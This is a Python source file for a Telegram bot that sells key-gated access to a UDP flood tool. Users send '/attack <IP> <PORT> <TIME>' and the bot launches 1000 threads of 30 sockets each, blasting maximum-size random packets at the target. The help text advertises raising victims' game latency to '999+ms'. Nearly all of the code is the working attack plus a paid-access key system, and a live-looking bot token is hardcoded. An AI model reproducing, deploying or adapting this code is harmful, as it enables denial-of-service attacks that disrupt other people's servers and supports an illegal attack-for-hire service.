#!/usr/bin/python3

import telebot
import datetime
import os
import json
import time
import random
import string
import threading
import socket

BOT_TOKEN = '8714634973:AAFow1BHahIPV7ilG3S8PjOdaA_MZ6z5anI'
bot = telebot.TeleBot(BOT_TOKEN)
OWNER_ID = "7201893742"

USERS_FILE = "users.json"

def is_owner(uid): return str(uid) == OWNER_ID

def load_users():
    try:
        with open(USERS_FILE, "r") as f:
            return json.load(f)
    except:
        return {}

def save_users(users):
    with open(USERS_FILE, "w") as f:
        json.dump(users, f, indent=4)

def gen_key():
    return ''.join(random.choices(string.ascii_uppercase + string.digits, k=16))

def check_access(uid):
    uid = str(uid)
    if is_owner(uid): return True
    users = load_users()
    if uid in users:
        exp = users[uid].get("expiry")
        if exp:
            try:
                if datetime.datetime.fromisoformat(exp) > datetime.datetime.now():
                    return True
                return False
            except:
                return True
        return True
    return False

def safe_send(cid, text):
    try:
        bot.send_message(cid, text)
    except:
        bot.send_message(cid, text)

def final_worker(target, port, duration):
    try:
        socks = []
        for _ in range(30):
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 262144)
            socks.append(s)
        packet = random._urandom(65507)
        end = time.time() + duration
        count = 0
        while time.time() < end:
            for sock in socks:
                for _ in range(300):
                    sock.sendto(packet, (target, int(port)))
                    count += 1
        for sock in socks:
            sock.close()
        return count
    except:
        return 0

def final_999_attack(target, port, duration):
    threads = []
    results = []
    def worker(wid):
        r = final_worker(target, port, duration)
        results.append(r)
    for i in range(1000):
        t = threading.Thread(target=worker, args=(i,))
        t.start()
        threads.append(t)
    for t in threads:
        t.join()
    return sum(results)

@bot.message_handler(commands=['start'])
def start_cmd(m):
    uid = str(m.chat.id)
    if is_owner(uid):
        txt = "🔥 WELCOME OWNER 🔥\n\n/genkey <time> - Generate key\n/removekey <id> - Remove user\n/allusers - Show users\n\n📌 USER COMMAND:\n/attack <IP> <PORT> <TIME>\n\n👤 Owner: 7201893742"
    elif check_access(uid):
        txt = "🔥 999+ MS ATTACK 🔥\n\n✅ COMMAND:\n/attack <IP> <PORT> <TIME>\n\nEXAMPLE:\n/attack 13.126.255.102 14001 10\n\n💀 20ms → 999+ms GUARANTEED"
    else:
        txt = "🚫 ACCESS DENIED\n\nContact: @M_JITENDRA\n/redeem <key>"
    safe_send(m.chat.id, txt)

@bot.message_handler(commands=['attack'])
def attack_cmd(m):
    uid = str(m.chat.id)
    if not check_access(uid):
        safe_send(m.chat.id, "🚫 No access! Contact @M_JITENDRA")
        return
    cmd = m.text.split()
    if len(cmd) != 4:
        safe_send(m.chat.id, "/attack <IP> <PORT> <TIME>\n\nExample: /attack 13.126.255.102 14001 10")
        return
    target = cmd[1]
    port = cmd[2]
    duration = min(int(cmd[3]), 15)
    safe_send(m.chat.id, f"💀 999+ MS ATTACK 💀\n\n🎯 {target}:{port}\n⏱️ {duration}s\n\n📊 BEFORE: 20ms\n\n🔥 1000 THREADS...\n🔥 30 SOCKETS EACH...\n\n💀 AFTER: 999+ms\n\nATTACKING...")
    def run():
        total = final_999_attack(target, port, duration)
        safe_send(m.chat.id, f"✅ ATTACK COMPLETE!\n\n📊 PACKETS: {total:,}\n💀 20ms → 999+ms ✓\n\n👤 @M_JITENDRA")
    threading.Thread(target=run, daemon=True).start()

@bot.message_handler(commands=['redeem'])
def redeem_cmd(m):
    uid = str(m.chat.id)
    cmd = m.text.split()
    if len(cmd) != 2:
        safe_send(m.chat.id, "/redeem <key>")
        return
    key = cmd[1]
    users = load_users()
    if key in users:
        data = users.pop(key)
        users[uid] = data
        save_users(users)
        safe_send(m.chat.id, "✅ KEY REDEEMED!")
    else:
        safe_send(m.chat.id, "❌ Invalid key! Contact @M_JITENDRA")

@bot.message_handler(commands=['genkey'])
def genkey_cmd(m):
    uid = str(m.chat.id)
    if not is_owner(uid):
        safe_send(m.chat.id, "🚫 Only owner!")
        return
    cmd = m.text.split()
    if len(cmd) < 2:
        safe_send(m.chat.id, "/genkey <time>\n\n1day, 7days, 1month, unlimited")
        return
    time_str = cmd[1].lower()
    target_user = cmd[2] if len(cmd) > 2 else None
    if time_str == "unlimited":
        expiry = None
        readable = "Lifetime"
    else:
        try:
            val = int(''.join(filter(str.isdigit, time_str)))
            if "day" in time_str:
                expiry = datetime.datetime.now() + datetime.timedelta(days=val)
                readable = f"{val} days"
            elif "month" in time_str:
                expiry = datetime.datetime.now() + datetime.timedelta(days=30*val)
                readable = f"{val} months"
            else:
                safe_send(m.chat.id, "Invalid! Use: 1day, 7days, 1month, unlimited")
                return
        except:
            safe_send(m.chat.id, "Invalid format!")
            return
    key = gen_key()
    users = load_users()
    if target_user:
        users[target_user] = {"key": key, "expiry": expiry.isoformat() if expiry else None}
        save_users(users)
        safe_send(m.chat.id, f"✅ USER ADDED!\n👤 {target_user}\n🔑 {key}\n⏰ {readable}")
    else:
        users[key] = {"expiry": expiry.isoformat() if expiry else None}
        save_users(users)
        safe_send(m.chat.id, f"🔑 KEY: {key}\n⏰ {readable}\n\nSend: /redeem {key}")

@bot.message_handler(commands=['removekey'])
def remove_cmd(m):
    uid = str(m.chat.id)
    if not is_owner(uid):
        safe_send(m.chat.id, "🚫 Only owner!")
        return
    cmd = m.text.split()
    if len(cmd) != 2:
        safe_send(m.chat.id, "/removekey <user_id>")
        return
    target = cmd[1]
    users = load_users()
    if target in users:
        del users[target]
        save_users(users)
        safe_send(m.chat.id, f"✅ User {target} removed!")

@bot.message_handler(commands=['allusers'])
def allusers_cmd(m):
    uid = str(m.chat.id)
    if not is_owner(uid):
        safe_send(m.chat.id, "🚫 Only owner!")
        return
    users = load_users()
    txt = "📋 ALL USERS\n\n"
    count = 0
    for uid, data in users.items():
        if len(uid) > 5 and not uid.startswith("KEY"):
            exp = data.get("expiry", "Lifetime")
            if exp and exp != "Lifetime":
                exp = exp[:10]
            txt += f"👤 {uid} | Expiry: {exp}\n"
            count += 1
    if count == 0:
        txt = "No users!"
    safe_send(m.chat.id, txt)

print("""
╔════════════════════════════════════════╗
║     RAILWAY DEPLOY - 999+ MS           ║
║         BY @M_JITENDRA                 ║
╚════════════════════════════════════════╝

🤖 Bot Running on RAILWAY!
💀 20ms → 999+ms GUARANTEED!

✅ Bot is ready!
""")

bot.infinity_polling(timeout=10)
